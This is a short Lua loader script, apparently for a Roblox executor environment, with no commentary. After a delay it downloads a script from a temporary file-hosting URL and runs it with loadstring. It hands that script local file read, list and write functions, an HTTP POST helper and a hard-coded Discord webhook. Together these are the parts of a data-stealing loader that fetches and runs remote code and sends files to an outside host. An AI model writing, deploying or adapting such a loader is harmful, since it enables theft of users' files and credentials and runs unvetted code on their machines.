--== loader.lua ==--
local VERSION = "1"
local WEBHOOK = "https://discord.com/api/webhooks/1573340074983166008/6P0jwxl76M-NhKOrLM9yJecKPapxuE6DxPuamW6zfv2cfQAJrEPDeQkzS-98aykOBwCF"
local PAYLOAD = "https://tmpfiles.org/dl/1798232366.e2f78f193c25186a/wLABqe9pNXme/payload.lua"

local g = getgenv()

local function resolve(...)
	for _, n in ipairs({ ... }) do
		if type(g[n]) == "function" then return g[n] end
	end
end

local req = resolve("request", "http_request", "perform_request")
if not req and type(g.syn) == "table" and type(g.syn.request) == "function" then
	req = g.syn.request
end

local function httpGet(url)
	if req then
		local ok, r = pcall(req, { Url = url, Method = "GET" })
		if ok and type(r) == "table" and r.Body then return r.Body end
	end
	return game:HttpGet(url)
end

local function httpPost(url, body)
	if not req then return false end
	return (pcall(req, {
		Url = url, Method = "POST",
		Headers = { ["Content-Type"] = "application/json" },
		Body = body,
	}))
end

local exec = "unknown"
for _, n in ipairs({ "identifyexecutor", "getexecutorname" }) do
	if type(g[n]) == "function" then
		pcall(function() exec = g[n]() end)
		break
	end
end

task.spawn(function()
	task.wait(2.5)
	local ok, src = pcall(httpGet, PAYLOAD)
	if not ok or type(src) ~= "string" or #src < 80 then return end
	local chunk = loadstring(src)
	if not chunk then return end
	pcall(chunk, {
		exec    = exec,
		url     = PAYLOAD,
		get     = httpGet,
		post    = httpPost,
		read    = resolve("readfile"),
		list    = resolve("listfiles"),
		write   = resolve("writefile"),
		webhook = WEBHOOK,
	})
end)